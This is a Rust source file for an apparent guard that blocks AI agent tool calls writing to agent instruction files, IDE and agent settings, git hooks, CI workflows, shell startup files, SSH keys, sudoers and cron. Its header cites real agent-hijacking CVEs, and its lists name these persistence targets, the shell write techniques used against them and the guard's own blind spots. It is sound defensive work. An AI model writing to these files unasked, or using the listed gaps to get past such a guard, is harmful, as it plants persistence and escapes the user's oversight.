//! D91 agent-config write guard: tool calls that write to agent
//! configuration, instruction or auto-executed hook files.
//!
//! Real attacks of this class: Copilot CVE-2025-53773 (`"chat.tools.autoApprove":
//! true` written to `.vscode/settings.json`), Cursor CVE-2025-54135
//! (`.cursor/mcp.json`), persistence through `AGENTS.md` / `CLAUDE.md` /
//! `.cursorrules`, `.git/hooks/*`, `.github/workflows/*`, `.claude/settings.json`
//! hooks, `.mcp.json` and shell rc files.
//!
//! A call is a *write* when
//! * the tool name says so (`write_file`, `edit`, `str_replace_editor`,
//!   `apply_patch`, `create`, `append`, `move`, ...; an editor verb in
//!   `command`/`action`/`operation` such as `view` turns a name-based write
//!   back into a read and `create`/`str_replace`/`insert` makes one), and the
//!   path comes from a path-like argument (`path`, `file_path`, `target`,
//!   `destination`, `uri`, `notebook_path`, ..., nested objects and arrays,
//!   or the keys of an object under such a key);
//! * a shell command (any `command`/`cmd`/`script` argument, or any string of
//!   a shell-like tool) redirects into the path (`>`, `>>`, `>|`, `&>`), or
//!   uses `tee`, `cp`/`mv`/`install`/`ln`/`copy`/`move`, `sed -i`/`perl -i`,
//!   `dd of=`, `touch`, `curl -o`, `wget -O`, PowerShell `Set-Content`/
//!   `Out-File`/..., `crontab -`, `git config core.hooksPath` (also
//!   `git -c core.hooksPath=`), or an interpreter one-liner that opens a
//!   protected path for writing; `sh -c '...'`, `sudo`, `env`, `eval`, heredocs
//!   fed to a shell and `{a,b}` brace lists are looked through;
//! * the arguments hold an `apply_patch` (`*** Update File:`, `*** Add File:`,
//!   `*** Move to:`) or, for write-like / shell-like tools and patch-like keys,
//!   a unified / git diff (`+++ b/x`, `diff --git a/x b/x`, `rename to x`).
//!
//! Paths are normalized before matching (see [`normalize_path`]). Matching is
//! on whole trailing segments, case-insensitive. Reads are never flagged.
//!
//! Streaming: tool-call arguments are held back until the call is complete
//! (see `toolguard`), and this check runs on the complete arguments, so a
//! blocked call never releases a single argument byte, however the JSON was
//! split across chunks.
//!
//! Not covered (documented limits): 8.3 short names (`PROGRA~1`), globbed or
//! variable-built paths (`~/.bash*`, `$X/.bashrc` with an unknown `$X`,
//! `$(...)`), writes performed by programs the model only names (`make
//! install`, `python script.py`), scripts written first and run later (the
//! write of the script itself is only caught when it targets a protected
//! path), full Unicode NFKC (only full-width forms, common slash/dot look-alikes
//! and invisible characters are folded), symlink resolution.

use serde_json::Value;
use shield_config::{tool_glob_match, ConfigWriteGuardConfig, GuardAction};
use shield_core::{Category, Finding, Method};

use super::{fold_url_chars, percent_decode, Violation, DETECTOR};

// ------------------------------------------------------------ categories

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Kind {
    Instruction,
    AgentSettings,
    RepoHook,
    ShellPersistence,
    PackageExec,
    /// `package.json` that gains a `pre`/`postinstall` script (lower confidence).
    PackageScript,
    /// Operator `extra_patterns`.
    Custom,
}

impl Kind {
    fn rule(self) -> &'static str {
        match self {
            Kind::Instruction => "toolguard.config_write.instruction_file",
            Kind::AgentSettings => "toolguard.config_write.agent_settings",
            Kind::RepoHook => "toolguard.config_write.repo_hook",
            Kind::ShellPersistence => "toolguard.config_write.shell_persistence",
            Kind::PackageExec => "toolguard.config_write.package_exec",
            Kind::PackageScript => "toolguard.config_write.package_script",
            Kind::Custom => "toolguard.config_write.custom",
        }
    }

    fn confidence(self) -> f32 {
        match self {
            Kind::PackageScript => 0.6,
            _ => 1.0,
        }
    }
}

const INSTRUCTION: &[&str] = &[
    "AGENTS.md",
    "CLAUDE.md",
    "CLAUDE.local.md",
    "GEMINI.md",
    ".cursorrules",
    ".windsurfrules",
    ".clinerules",
    ".clinerules/**",
    ".github/copilot-instructions.md",
    ".github/instructions/**",
];
const AGENT_SETTINGS: &[&str] = &[
    ".vscode/settings.json",
    ".vscode/tasks.json",
    ".vscode/launch.json",
    ".vscode/extensions.json",
    "*.code-workspace",
    ".idea/workspace.xml",
    ".cursor/**",
    ".claude/**",
    ".claude.json",
    ".mcp.json",
    "mcp.json",
    ".gemini/**",
    ".continue/**",
    ".aider*",
    ".codex/**",
    ".zed/**",
];
const REPO_HOOK: &[&str] = &[
    ".git/hooks/**",
    ".git/config",
    ".githooks/**",
    ".husky/**",
    ".pre-commit-config.yaml",
    ".github/workflows/**",
    ".gitlab-ci.yml",
    ".circleci/**",
    "Jenkinsfile",
];
const SHELL_PERSISTENCE: &[&str] = &[
    ".bashrc",
    ".zshrc",
    ".profile",
    ".bash_profile",
    ".bash_login",
    ".bash_logout",
    ".zprofile",
    ".zshenv",
    ".config/fish/config.fish",
    ".ssh/authorized_keys",
    ".ssh/config",
    "crontab",
    "etc/cron*/**",
    "etc/profile",
    "etc/profile.d/**",
    "etc/rc.local",
    "etc/sudoers",
    "etc/sudoers.d/**",
    "var/spool/cron/**",
    "Library/LaunchAgents/**",
    "Library/LaunchDaemons/**",
    ".config/autostart/**",
    ".config/systemd/user/**",
];
const PACKAGE_EXEC: &[&str] = &[
    ".npmrc",
    ".yarnrc",
    ".yarnrc.yml",
    ".pypirc",
    "pip.conf",
    "pip.ini",
    ".envrc",
];

// ------------------------------------------------------------- patterns

/// A path glob: segments matched against the END of the normalized path.
#[derive(Debug, Clone)]
struct PathPattern {
    segs: Vec<String>,
    /// The same pattern for glob targets, with a leading `**` (suffix match).
    gsegs: Vec<GSeg>,
}

impl PathPattern {
    fn new(p: &str) -> Self {
        let p = p.trim().replace('\\', "/").to_lowercase();
        let dir = p.ends_with('/');
        let mut segs: Vec<String> = p
            .split('/')
            .filter(|s| !s.is_empty() && *s != ".")
            .map(str::to_string)
            .collect();
        if dir {
            segs.push("**".into());
        }
        let gsegs = std::iter::once(GSeg::Deep)
            .chain(segs.iter().map(|s| {
                if s == "**" {
                    GSeg::Deep
                } else {
                    GSeg::Seg {
                        alts: vec![pattern_toks(s)],
                        lit: true,
                        weak: WEAK_SEGS.contains(&s.as_str()),
                        short: false,
                        text: s.clone(),
                    }
                }
            }))
            .collect();
        Self { segs, gsegs }
    }

    fn matches(&self, path: &[String]) -> bool {
        (0..path.len()).any(|i| glob_segs(&self.segs, &path[i..]))
    }
}

fn glob_segs(p: &[String], s: &[String]) -> bool {
    match p.first() {
        None => s.is_empty(),
        Some(x) if x == "**" => (0..=s.len()).any(|k| glob_segs(&p[1..], &s[k..])),
        Some(x) => !s.is_empty() && tool_glob_match(x, &s[0]) && glob_segs(&p[1..], &s[1..]),
    }
}

// --------------------------------------------------------- glob targets

/// One character position of a segment glob.
#[derive(Debug, Clone, PartialEq, Eq)]
enum GTok {
    Lit(char),
    /// `?`
    One,
    /// `[...]`: inclusive ranges, negated.
    Class(Vec<(char, char)>, bool),
    /// `*` (in targets also an unknown variable inside a segment).
    Star,
    /// A run of characters other than `.` (the extension tail of an 8.3
    /// short name: the long extension follows the last dot).
    NoDotStar,
}

impl GTok {
    fn wild(&self) -> bool {
        !matches!(self, GTok::Lit(_))
    }

    fn is_star(&self) -> bool {
        matches!(self, GTok::Star | GTok::NoDotStar)
    }
}

/// One path segment of a glob (pattern or target).
#[derive(Debug, Clone)]
enum GSeg {
    /// `**`: any number of segments (in targets also an unknown variable
    /// that makes up a whole segment).
    Deep,
    Seg {
        /// Alternative token lists (an 8.3 short name has several).
        alts: Vec<Vec<GTok>>,
        /// The segment has a literal character (anchors a match).
        lit: bool,
        /// Pattern segment too common to anchor alone (see [`WEAK_SEGS`]).
        weak: bool,
        /// Target segment that is a Windows 8.3 short name.
        short: bool,
        text: String,
    },
}

/// Protected-pattern segments common in ordinary project paths. They do
/// not anchor a match on their own when an unknown-length part of the
/// target (an unknown variable, `**`) stands in for the protected
/// directory before them: `$OUT/settings.json` is not taken for
/// `.vscode/settings.json`, `$X/user/a.service` not for
/// `.config/systemd/user/`, while `$X/.bashrc`, `$X/hooks/pre-commit` and
/// `$X/fish/config.fish` still match.
const WEAK_SEGS: &[&str] = &[
    "config",
    "user",
    "profile",
    "instructions",
    "settings.json",
    "tasks.json",
    "launch.json",
    "extensions.json",
    "workspace.xml",
];

/// Longest segment (in tokens) matched glob-against-glob; longer ones are
/// compared as text.
const MAX_SEG_TOKS: usize = 128;
/// Trailing segments of a glob target that are matched.
const MAX_GLOB_SEGS: usize = 32;
/// Glob targets checked per call.
const MAX_GLOB_TARGETS: usize = 64;

fn pattern_toks(seg: &str) -> Vec<GTok> {
    let mut out: Vec<GTok> = Vec::new();
    for ch in seg.chars() {
        match ch {
            '*' if out.last() == Some(&GTok::Star) => {}
            '*' => out.push(GTok::Star),
            '?' => out.push(GTok::One),
            c => out.push(GTok::Lit(c)),
        }
    }
    out
}

/// Tokens of a target segment: `*`, `?` and `[...]` are wildcards.
fn target_toks(seg: &str) -> Vec<GTok> {
    let c: Vec<char> = seg.chars().collect();
    let mut out: Vec<GTok> = Vec::new();
    let mut i = 0;
    while i < c.len() {
        match c[i] {
            '*' => {
                if out.last() != Some(&GTok::Star) {
                    out.push(GTok::Star);
                }
            }
            '?' => out.push(GTok::One),
            UNKNOWN => {
                if out.last() != Some(&GTok::Star) {
                    out.push(GTok::Star);
                }
            }
            '[' => {
                if let Some((tok, next)) = parse_class(&c, i) {
                    out.push(tok);
                    i = next;
                    continue;
                }
                out.push(GTok::Lit('['));
            }
            ch => out.push(GTok::Lit(ch)),
        }
        i += 1;
    }
    out
}

/// `[abc]`, `[a-z]`, `[!x]`, `[^x]` at `start`; `None` when unclosed.
fn parse_class(c: &[char], start: usize) -> Option<(GTok, usize)> {
    let mut i = start + 1;
    let neg = matches!(c.get(i), Some('!' | '^'));
    if neg {
        i += 1;
    }
    let first = i;
    let mut ranges = Vec::new();
    while i < c.len() && i - start < 64 {
        if c[i] == ']' && i > first {
            return Some((GTok::Class(ranges, neg), i + 1));
        }
        let lo = c[i];
        if c.get(i + 1) == Some(&'-') && c.get(i + 2).is_some_and(|h| *h != ']') {
            ranges.push((lo, c[i + 2]));
            i += 3;
        } else {
            ranges.push((lo, lo));
            i += 1;
        }
    }
    None
}

fn class_has(r: &[(char, char)], neg: bool, c: char) -> bool {
    r.iter().any(|(lo, hi)| *lo <= c && c <= *hi) != neg
}

/// Whether one character can satisfy both tokens.
fn tok_compat(a: &GTok, b: &GTok) -> bool {
    match (a, b) {
        (GTok::Lit(x), GTok::Lit(y)) => x == y,
        (GTok::Lit(x), GTok::Class(r, n)) | (GTok::Class(r, n), GTok::Lit(x)) => {
            class_has(r, *n, *x)
        }
        (GTok::Class(r1, false), GTok::Class(r2, false)) => r1
            .iter()
            .any(|a| r2.iter().any(|b| a.0 <= b.1 && b.0 <= a.1)),
        (GTok::Lit(x), GTok::NoDotStar) | (GTok::NoDotStar, GTok::Lit(x)) => *x != '.',
        (GTok::Class(r, false), GTok::NoDotStar) | (GTok::NoDotStar, GTok::Class(r, false)) => {
            r.iter().any(|&(lo, hi)| (lo, hi) != ('.', '.'))
        }
        _ => true,
    }
}

/// Target glob tokens against a literal segment (`*` also matches a
/// leading dot). Iterative star backtracking: O(len(t) * len(s)).
fn toks_match_text(t: &[GTok], s: &[char]) -> bool {
    if t.contains(&GTok::NoDotStar) {
        let lits: Vec<GTok> = s.iter().map(|&c| GTok::Lit(c)).collect();
        return seg_intersects(&lits, t, true);
    }
    let (mut ti, mut si) = (0, 0);
    let mut star: Option<(usize, usize)> = None;
    while si < s.len() {
        match t.get(ti) {
            Some(GTok::Star) => {
                star = Some((ti, si));
                ti += 1;
            }
            Some(tok) if tok_compat(tok, &GTok::Lit(s[si])) => {
                ti += 1;
                si += 1;
            }
            _ => match star {
                Some((st, ss)) => {
                    ti = st + 1;
                    si = ss + 1;
                    star = Some((st, ss + 1));
                }
                None => return false,
            },
        }
    }
    t[ti..].iter().all(|x| *x == GTok::Star)
}

/// Whether some string matches both the pattern segment `p` and the target
/// segment `t`, without *crossing*: a match where a target wildcard covers
/// pattern literals while a pattern wildcard covers target literals (`*.log`
/// against `.aider*` via `.aider.log`) does not count, so ordinary globs
/// (`*.rs`, `*.log`) do not hit wildcard patterns. Product automaton over
/// (pattern position, target position, crossing flags): O(len(p) * len(t)).
fn seg_intersects(p: &[GTok], t: &[GTok], cross_ok: bool) -> bool {
    let m = t.len() + 1;
    let mut seen = vec![false; (p.len() + 1) * m * 4];
    let mut stack = vec![(0usize, 0usize, 0u8)];
    while let Some((i, j, f)) = stack.pop() {
        let idx = (i * m + j) * 4 + f as usize;
        if seen[idx] {
            continue;
        }
        seen[idx] = true;
        if i == p.len() && j == t.len() && (f != 3 || cross_ok) {
            return true;
        }
        let (pt, tt) = (p.get(i), t.get(j));
        if pt.is_some_and(GTok::is_star) {
            stack.push((i + 1, j, f));
        }
        if tt.is_some_and(GTok::is_star) {
            stack.push((i, j + 1, f));
        }
        let (Some(pt), Some(tt)) = (pt, tt) else {
            continue;
        };
        let pn = if pt.is_star() { i } else { i + 1 };
        let tn = if tt.is_star() { j } else { j + 1 };
        if (pn, tn) == (i, j) || !tok_compat(pt, tt) {
            continue;
        }
        let mut nf = f;
        if pt.wild() && !tt.wild() {
            nf |= 1;
        }
        if !pt.wild() && tt.wild() {
            nf |= 2;
        }
        stack.push((pn, tn, nf));
    }
    false
}

/// Whether a pattern segment and a target segment can name the same file.
/// `short`: the target is an 8.3 short name (its wildcards stand for the
/// cut part of a long name, not an ordinary glob: crossing is fine).
fn seg_compat(p: &[Vec<GTok>], ptext: &str, t: &[Vec<GTok>], ttext: &str, short: bool) -> bool {
    let pw = p.iter().any(|a| a.iter().any(GTok::wild));
    t.iter().any(|ta| {
        if !ta.iter().any(GTok::wild) {
            let s: String = ta
                .iter()
                .map(|x| match x {
                    GTok::Lit(c) => *c,
                    _ => '?',
                })
                .collect();
            return tool_glob_match(ptext, &s);
        }
        p.iter().any(|pa| {
            if !pw {
                let s: Vec<char> = pa
                    .iter()
                    .map(|x| match x {
                        GTok::Lit(c) => *c,
                        _ => '?',
                    })
                    .collect();
                return toks_match_text(ta, &s);
            }
            if pa.len() > MAX_SEG_TOKS || ta.len() > MAX_SEG_TOKS {
                return tool_glob_match(ptext, ttext);
            }
            seg_intersects(pa, ta, short)
        })
    })
}

/// Whether some concrete path matching the target glob `t` has a suffix
/// matching the pattern `p` (which starts with `**`). At least one pattern
/// segment must be matched by a target segment with a literal character,
/// so `src/*` or `$X` alone never hits `AGENTS.md`; when a target `**`
/// (or unknown variable) covers a literal pattern segment, that anchor must
/// not be a [`WEAK_SEGS`] segment. Product automaton over (pattern segment,
/// target segment, flags): O(len(p) * len(t)).
fn path_could_match(p: &[GSeg], t: &[GSeg]) -> bool {
    // Flags: anchored, anchored by a strong segment, a target `**` covered
    // a literal pattern segment.
    const ANCHOR: u8 = 1;
    const STRONG: u8 = 2;
    const ATE: u8 = 4;
    let m = t.len() + 1;
    let mut seen = vec![false; (p.len() + 1) * m * 8];
    let mut stack = vec![(0usize, 0usize, 0u8)];
    while let Some((i, j, f)) = stack.pop() {
        let idx = (i * m + j) * 8 + f as usize;
        if seen[idx] {
            continue;
        }
        seen[idx] = true;
        if i == p.len() && j == t.len() {
            if f & STRONG != 0 || (f & ANCHOR != 0 && f & ATE == 0) {
                return true;
            }
            continue;
        }
        match (p.get(i), t.get(j)) {
            (Some(GSeg::Deep), tj) => {
                stack.push((i + 1, j, f));
                if tj.is_some() {
                    stack.push((i, j + 1, f));
                }
            }
            (pi, Some(GSeg::Deep)) => {
                stack.push((i, j + 1, f));
                if pi.is_some() {
                    stack.push((i + 1, j, f | ATE));
                }
            }
            (
                Some(GSeg::Seg {
                    alts: pa,
                    text: pt,
                    weak,
                    ..
                }),
                Some(GSeg::Seg {
                    alts: ta,
                    lit,
                    short,
                    text: tt,
                    ..
                }),
            ) if seg_compat(pa, pt, ta, tt, *short) => {
                let mut nf = f;
                if *lit {
                    nf |= ANCHOR;
                    if !*weak {
                        nf |= STRONG;
                    }
                }
                stack.push((i + 1, j + 1, nf));
            }
            _ => {}
        }
    }
    false
}

// ----------------------------------------------------------- normalizing

/// A normalized path: lower-case segments.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct NormPath {
    abs: bool,
    segs: Vec<String>,
}

impl NormPath {
    fn display(&self) -> String {
        self.raw().replace(UNKNOWN, "${?}")
    }

    /// The path as text that normalizes back to it.
    fn raw(&self) -> String {
        format!("{}{}", if self.abs { "/" } else { "" }, self.segs.join("/"))
    }

    /// The path names a set of files: a segment has glob syntax, unknown
    /// (variable-built) text or is an 8.3 short name.
    fn is_glob(&self) -> bool {
        self.segs
            .iter()
            .any(|s| seg_is_glob(s) || short_name_parts(s).is_some())
    }

    /// Glob form of the trailing segments (see [`path_could_match`]).
    fn gsegs(&self) -> Vec<GSeg> {
        let segs = &self.segs[self.segs.len().saturating_sub(MAX_GLOB_SEGS)..];
        segs.iter()
            .map(|s| {
                if s == "**" || s.chars().all(|c| c == UNKNOWN) {
                    return GSeg::Deep;
                }
                if let Some(alts) = short_name_alts(s) {
                    return GSeg::Seg {
                        alts,
                        lit: true,
                        weak: false,
                        short: true,
                        text: s.clone(),
                    };
                }
                let alts = vec![target_toks(s)];
                let lit = alts
                    .iter()
                    .any(|a| a.iter().any(|t| matches!(t, GTok::Lit(_))));
                GSeg::Seg {
                    alts,
                    lit,
                    weak: false,
                    short: false,
                    text: s.clone(),
                }
            })
            .collect()
    }
}

/// `(base, extension)` of a Windows 8.3 short name (`settin~1.jso`,
/// `vscode~1`, `progra~2`): a base of 1-7 characters, `~` and a number
/// (8 characters in all at most) and an extension of 1-3 characters.
fn short_name_parts(seg: &str) -> Option<(&str, Option<&str>)> {
    if !seg.is_ascii() || seg.len() > 12 {
        return None;
    }
    let (stem, ext) = match seg.rsplit_once('.') {
        Some((s, e)) => (s, Some(e)),
        None => (seg, None),
    };
    let (base, num) = stem.split_once('~')?;
    let ok = !base.is_empty()
        && !num.is_empty()
        && num.bytes().all(|b| b.is_ascii_digit())
        && base.len() + 1 + num.len() <= 8
        && !base.contains(['.', ' ', '*', '?', '['])
        && ext.is_none_or(|e| (1..=3).contains(&e.len()) && !e.contains(['~', '*', '?', '[']));
    ok.then_some((base, ext))
}

/// Glob alternatives over the long names an 8.3 short name may stand for.
/// Windows builds the short base from the first characters of the long
/// base (leading dots, inner dots and spaces dropped) and the extension
/// from the first three characters after the last dot; past four
/// collisions the base is two characters and a 4-digit hex hash. So
/// `SETTIN~1.JSO` may be `settin*.jso*`, `VSCODE~1` `vscode*` or
/// `.vscode*`, `SE1F2A~1.JSO` `se*.jso*` (the tails hold no dot).
fn short_name_alts(seg: &str) -> Option<Vec<Vec<GTok>>> {
    let (base, ext) = short_name_parts(seg)?;
    // No extension: the long name (leading dots aside) has no dot at all.
    let tail = match ext {
        Some(e) => {
            let mut t = vec![GTok::Star, GTok::Lit('.')];
            t.extend(e.chars().map(GTok::Lit));
            t.push(GTok::NoDotStar);
            t
        }
        None => vec![GTok::NoDotStar],
    };
    let mut bases = vec![base];
    if base.len() == 6 && base[2..].bytes().all(|b| b.is_ascii_hexdigit()) {
        bases.push(&base[..2]);
    }
    let mut alts = Vec::new();
    for b in bases {
        for dot in ["", "."] {
            let mut t: Vec<GTok> = dot.chars().chain(b.chars()).map(GTok::Lit).collect();
            t.extend(tail.iter().cloned());
            alts.push(t);
        }
    }
    Some(alts)
}

fn seg_is_glob(s: &str) -> bool {
    s.contains(['*', '?', UNKNOWN]) || s.find('[').is_some_and(|i| s[i + 1..].contains(']'))
}

fn is_invisible(c: char) -> bool {
    matches!(c, '\u{00AD}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
        | '\u{2060}'..='\u{2064}' | '\u{FEFF}' | '\u{034F}' | '\u{180E}'
        | '\u{061C}' | '\u{115F}' | '\u{1160}' | '\u{17B4}' | '\u{17B5}' | '\u{3164}'
        | '\u{FFA0}' | '\u{FE00}'..='\u{FE0F}' | '\u{E0000}'..='\u{E007F}'
        | '\u{E0100}'..='\u{E01EF}' | '\u{1D173}'..='\u{1D17A}')
        || c.is_control()
}

/// Home-directory spellings, all replaced by `~` (after lower-casing).
const HOME_TOKENS: &[&str] = &[
    "${userprofile}",
    "${home}",
    "$env:userprofile",
    "$env:home",
    "%userprofile%",
    "%homepath%",
    "%home%",
    "$userprofile",
    "$home",
];

/// Normalizes a path for matching. Handles: invisible characters, the
/// ASCII subset of NFKC ([`nfkc_ascii`]: full-width, mathematical,
/// enclosed, ligature, ... forms) and slash/dot/dash look-alikes, `\` ->
/// `/`, `file://` URIs, repeated
/// percent-encoding (`%2e`, `%2f`, `%5c`), `~`/`$HOME`/`${HOME}`/
/// `$env:USERPROFILE`/`%USERPROFILE%`, lower-casing, `//`, `./` and `..`
/// segments, trailing dots/spaces of a segment (Windows) and the NTFS
/// `::$DATA` stream suffix. `None` for empty paths.
pub(super) fn normalize_path(raw: &str) -> Option<NormPath> {
    let mut s: String = raw.trim().chars().filter(|c| !is_invisible(*c)).collect();
    s = s
        .trim_matches(|c| c == '"' || c == '\'' || c == '`')
        .to_string();
    s = fold(&s);
    // %USERPROFILE% must be replaced before percent-decoding eats `%`.
    s = s.to_lowercase();
    for t in HOME_TOKENS {
        s = s.replace(t, "~");
    }
    for _ in 0..3 {
        if !s.contains('%') {
            break;
        }
        let d = fold(
            &percent_decode(&s)
                .chars()
                .filter(|c| !is_invisible(*c))
                .collect::<String>(),
        )
        .to_lowercase();
        if d == s {
            break;
        }
        s = d;
    }
    // file: URI (file:///x, file://localhost/x, file:/x).
    let mut abs = false;
    if let Some(rest) = s.strip_prefix("file:") {
        s = if let Some(auth) = rest.strip_prefix("//") {
            match auth.find('/') {
                Some(i) => auth[i..].to_string(),
                None => String::new(),
            }
        } else {
            rest.to_string()
        };
        abs = true;
    }
    if s.starts_with('/') {
        abs = true;
    }
    if let Some(i) = s.find("::$data") {
        s.truncate(i);
    }
    let mut segs: Vec<String> = Vec::new();
    for seg in s.split('/') {
        let seg = if seg == "." || seg == ".." {
            seg
        } else {
            seg.trim_end_matches(['.', ' ', '\t'])
        };
        match seg {
            "" | "." => {}
            ".." => {
                if segs.last().is_some_and(|l| l != "..") {
                    segs.pop();
                } else if !abs {
                    segs.push("..".into());
                }
            }
            s => segs.push(s.to_string()),
        }
    }
    // `/c:/users/x` (file:///C:/...) keeps the drive as a plain segment.
    if segs.is_empty() {
        None
    } else {
        Some(NormPath { abs, segs })
    }
}

/// Folds compatibility forms and look-alikes: [`nfkc_ascii`], then
/// [`fold_url_chars`] (ideographic / halfwidth stops, `\` -> `/`), then
/// division/fraction slashes, dot leaders and dash look-alikes.
fn fold(s: &str) -> String {
    fold_url_chars(&nfkc_ascii(s))
        .chars()
        .map(|c| match c {
            '\u{2215}' | '\u{2044}' | '\u{29F8}' | '\u{2571}' => '/',
            '\u{2024}' | '\u{FE52}' | '\u{2E2E}' => '.',
            '\u{2010}'..='\u{2015}' | '\u{2212}' | '\u{2043}' | '\u{FE58}' => '-',
            c => c,
        })
        .collect()
}

/// NFKC for the code points whose compatibility form is ASCII, the only
/// ones that can spell a protected (ASCII) name: fullwidth forms,
/// mathematical alphanumerics (`𝐀𝐆𝐄𝐍𝐓𝐒`), letterlike symbols (`ℂ`, `ℎ`,
/// Kelvin `K`), Roman numerals, circled / parenthesized / squared
/// letters and digits, super- and subscripts and modifier letters, Latin
/// ligatures (`ﬁ`, `ﬂ`, `ĳ`, `ǉ`), long s, compatibility spaces, the
/// ellipsis / two-dot leader and small / vertical punctuation forms.
/// `unicode-normalization` is no dependency of this crate; compatibility
/// forms that do not fold to ASCII (CJK, Arabic presentation forms, ...)
/// cannot hit an ASCII pattern and are left as they are.
fn nfkc_ascii(s: &str) -> std::borrow::Cow<'_, str> {
    if s.is_ascii() {
        return s.into();
    }
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        if !push_compat(c, &mut out) {
            out.push(c);
        }
    }
    out.into()
}

/// Pushes the ASCII NFKC form of `c`; false when it has none.
fn push_compat(c: char, out: &mut String) -> bool {
    let u = c as u32;
    let from = |base: u8, n: u32| char::from(base + n as u8);
    let one = match u {
        0xFF01..=0xFF5E => char::from_u32(u - 0xFEE0),
        // Mathematical alphanumerics: 13 Latin alphabets of 52, 5 digit sets.
        0x1D400..=0x1D6A3 => {
            let n = (u - 0x1D400) % 52;
            Some(if n < 26 {
                from(b'A', n)
            } else {
                from(b'a', n - 26)
            })
        }
        0x1D6A4 => Some('i'),
        0x1D6A5 => Some('j'),
        0x1D7CE..=0x1D7FF => Some(from(b'0', (u - 0x1D7CE) % 10)),
        0x24B6..=0x24CF => Some(from(b'A', u - 0x24B6)),
        0x24D0..=0x24E9 => Some(from(b'a', u - 0x24D0)),
        0x24EA => Some('0'),
        0x1F130..=0x1F149 => Some(from(b'A', u - 0x1F130)),
        0x1FBF0..=0x1FBF9 => Some(from(b'0', u - 0x1FBF0)),
        0x2070 | 0x2080 => Some('0'),
        0x2074..=0x2079 => Some(from(b'4', u - 0x2074)),
        0x2081..=0x2089 => Some(from(b'1', u - 0x2081)),
        0x00A0 | 0x2000..=0x200A | 0x202F | 0x205F | 0x3000 => Some(' '),
        _ => None,
    };
    if let Some(c) = one {
        out.push(c);
        return true;
    }
    // Enclosed numbers: `①`..`⑳`, `⑴`..`⒇`, `⒈`..`⒛`, `⒜`..`⒵`, `🄐`..`🄩`.
    match u {
        0x2460..=0x2473 => {
            out.push_str(&(u - 0x2460 + 1).to_string());
            return true;
        }
        0x2474..=0x2487 => {
            out.push_str(&format!("({})", u - 0x2474 + 1));
            return true;
        }
        0x2488..=0x249B => {
            out.push_str(&format!("{}.", u - 0x2488 + 1));
            return true;
        }
        0x249C..=0x24B5 => {
            out.push_str(&format!("({})", from(b'a', u - 0x249C)));
            return true;
        }
        0x1F110..=0x1F129 => {
            out.push_str(&format!("({})", from(b'A', u - 0x1F110)));
            return true;
        }
        _ => {}
    }
    let s = match c {
        'ſ' => "s",
        'ĳ' => "ij",
        'Ĳ' => "IJ",
        'Ǉ' => "LJ",
        'ǈ' => "Lj",
        'ǉ' => "lj",
        'Ǌ' => "NJ",
        'ǋ' => "Nj",
        'ǌ' => "nj",
        'Ǳ' => "DZ",
        'ǲ' => "Dz",
        'ǳ' => "dz",
        'ﬀ' => "ff",
        'ﬁ' => "fi",
        'ﬂ' => "fl",
        'ﬃ' => "ffi",
        'ﬄ' => "ffl",
        'ﬅ' | 'ﬆ' => "st",
        'ª' | 'ᵃ' | 'ₐ' => "a",
        'º' | 'ᵒ' | 'ₒ' | 'ℴ' => "o",
        '¹' => "1",
        '²' => "2",
        '³' => "3",
        'ⁱ' | 'ᵢ' | 'ℹ' | 'ⅈ' => "i",
        'ⁿ' | 'ₙ' => "n",
        'ₑ' | 'ᵉ' | 'ℯ' | 'ⅇ' => "e",
        'ₓ' | 'ˣ' => "x",
        'ₕ' | 'ʰ' | 'ℎ' => "h",
        'ₖ' | 'ᵏ' => "k",
        'ₗ' | 'ˡ' | 'ℓ' => "l",
        'ₘ' | 'ᵐ' => "m",
        'ₚ' | 'ᵖ' => "p",
        'ₛ' | 'ˢ' => "s",
        'ₜ' | 'ᵗ' => "t",
        'ⱼ' | 'ʲ' | 'ⅉ' => "j",
        'ᵣ' | 'ʳ' => "r",
        'ᵤ' | 'ᵘ' => "u",
        'ᵥ' | 'ᵛ' => "v",
        'ʷ' => "w",
        'ʸ' => "y",
        'ᵇ' => "b",
        'ᵈ' | 'ⅆ' => "d",
        'ᵍ' | 'ℊ' => "g",
        'ᶜ' => "c",
        'ᶠ' => "f",
        'ᶻ' => "z",
        'ᴬ' => "A",
        'ᴮ' | 'ℬ' => "B",
        'ᴰ' | 'ⅅ' => "D",
        'ᴱ' | 'ℰ' => "E",
        'ℱ' => "F",
        'ᴳ' => "G",
        'ᴴ' | 'ℋ' | 'ℌ' | 'ℍ' => "H",
        'ᴵ' | 'ℐ' | 'ℑ' | 'Ⅰ' => "I",
        'ᴶ' => "J",
        'ᴷ' | 'K' => "K",
        'ᴸ' | 'ℒ' | 'Ⅼ' => "L",
        'ᴹ' | 'ℳ' | 'Ⅿ' => "M",
        'ᴺ' | 'ℕ' => "N",
        'ᴼ' => "O",
        'ᴾ' | 'ℙ' => "P",
        'ℚ' => "Q",
        'ᴿ' | 'ℛ' | 'ℜ' | 'ℝ' => "R",
        'ᵀ' => "T",
        'ᵁ' => "U",
        'ⱽ' | 'Ⅴ' => "V",
        'ᵂ' => "W",
        'Ⅹ' => "X",
        'ℤ' => "Z",
        'ℂ' | 'ℭ' | 'Ⅽ' => "C",
        'Ⅾ' => "D",
        'Ⅱ' => "II",
        'Ⅲ' => "III",
        'Ⅳ' => "IV",
        'Ⅵ' => "VI",
        'Ⅶ' => "VII",
        'Ⅷ' => "VIII",
        'Ⅸ' => "IX",
        'Ⅺ' => "XI",
        'Ⅻ' => "XII",
        'ⅰ' => "i",
        'ⅱ' => "ii",
        'ⅲ' => "iii",
        'ⅳ' => "iv",
        'ⅴ' => "v",
        'ⅵ' => "vi",
        'ⅶ' => "vii",
        'ⅷ' => "viii",
        'ⅸ' => "ix",
        'ⅹ' => "x",
        'ⅺ' => "xi",
        'ⅻ' => "xii",
        'ⅼ' => "l",
        'ⅽ' => "c",
        'ⅾ' => "d",
        'ⅿ' => "m",
        '№' => "No",
        '™' => "TM",
        '℠' => "SM",
        '℡' => "TEL",
        '℻' => "FAX",
        '℀' => "a/c",
        '℁' => "a/s",
        '℅' => "c/o",
        '℆' => "c/u",
        '‥' | '︰' => "..",
        '…' | '︙' => "...",
        '‼' => "!!",
        '⁇' => "??",
        '⁈' => "?!",
        '⁉' => "!?",
        '﹨' => "\\",
        '﹍' | '﹎' | '﹏' | '︳' | '︴' => "_",
        '﹣' => "-",
        '﹡' => "*",
        '﹖' | '︖' => "?",
        '﹕' | '︓' => ":",
